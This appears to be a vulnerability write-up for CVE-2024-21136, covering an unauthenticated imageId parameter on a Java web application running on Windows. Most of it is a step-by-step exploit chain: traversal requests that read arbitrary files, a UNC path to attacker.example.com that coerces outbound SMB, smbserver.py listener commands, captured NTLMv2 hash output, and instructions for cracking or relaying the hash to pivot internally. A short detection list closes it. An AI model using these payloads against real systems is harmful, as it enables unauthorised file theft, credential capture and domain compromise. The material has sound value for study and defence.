# Unauthenticated Image Parameter LFI and UNC Path SMB Coercion for NTLMv2 Hash Capture

CVE: CVE-2024-21136
Severity: P1 — Unauthenticated LFI + credential theft chain

## Overview

Pre-auth asset-serving endpoints accepting `imageId` param enable two zero-auth chains:

1. **LFI:** Windows backslash traversal (`..\..\`) escapes asset dir → arbitrary file read.
2. **SMB Coercion:** UNC path values (`\\attacker.example.com\share`) cause app to initiate outbound SMB → leaks NTLMv2 hashes.

Both chains zero-auth, same param. Java on Windows handles UNC paths natively.

---

## Indicators of Vulnerability

- Unauth/light-auth endpoint serving files by name/ID param
- App on Windows (UNC requires Windows/NTLM)
- Normal request returns binary asset, HTTP 200

```
GET /app/cheetahImages?imageId=_imagePromptLoginPwd HTTP/1.1
Host: target.example.com:8443

HTTP/1.1 200 OK
Content-Type: image/png
```

---

## Variant 1: Local File Read via ../

```
GET /app/cheetahImages?imageId=..\..\..\..\windows\win.ini HTTP/1.1
Host: target.example.com:8443

HTTP/1.1 200 OK
Content-Length: 92

; for 16-bit app support
[fonts]
[extensions]
...
```

Enables: config read (DB creds, API keys), Java keystores, app logs, filesystem mapping.

Adjust depth (`..\..\`) per app working dir.

---

## Variant 2: UNC Path → Outbound SMB → NTLMv2 Hash Capture

**Step 1:** Start SMB listener:
```bash
smbserver.py -smb2support share /tmp/share
```

**Step 2:** Send UNC path:
```
GET /app/cheetahImages?imageId=\\attacker.example.com\share HTTP/1.1
Host: target.example.com:8443

HTTP/1.1 500 Server Error
java.io.FileNotFoundException: \\attacker.example.com\share (You can't access this shared folder...)
```

500 expected — file open failed but NTLM handshake completed. Hash captured regardless.

**Step 3:** Captured hash:
```
[*] Incoming connection (10.10.10.10,63428)
[*] User DOMAIN\serviceaccount authenticated
[*] serviceaccount::DOMAIN:aaaaaaaaaaaaaaaa:6...5:01...00
```

NTLMv2 hash → crack offline (hashcat mode 5600) or relay (`ntlmrelayx.py`).

UNC directory listing also possible:
```
GET /app/cheetahImages?imageId=\\attacker.example.com\C$\ HTTP/1.1
```

SMB coercion succeeds even when guest access disabled — NTLM handshake before access control eval.

---

## Validation and Impact

1. Confirm asset endpoint reachable without auth
2. Probe traversal depth with `?imageId=..\..\windows\win.ini`
3. Enumerate sensitive paths: configs, keystores, cred stores, logs
4. Set up `smbserver.py`, send `?imageId=\\attacker.example.com\share` → capture hash
5. Crack or relay to pivot internal

Both chains complete unauth from same network segment.

---

## Key Takeaways

- **Single param, dual exploit:** unsanitized path param on unauth endpoint = local file read + outbound credential theft.
- **Windows UNC coercion:** Java on Windows resolves UNC natively. Any `File.open()` on Windows with attacker input = potential coercion primitive.
- **LFI + hash capture = P1:** Even without RCE, configs + cracked service hash → domain compromise in corporate Windows.
- **Detection:** `..` or `..\..\` in params; `\\` in any param; outbound SMB (TCP 445) from web server; NTLM auth events to unexpected hosts.
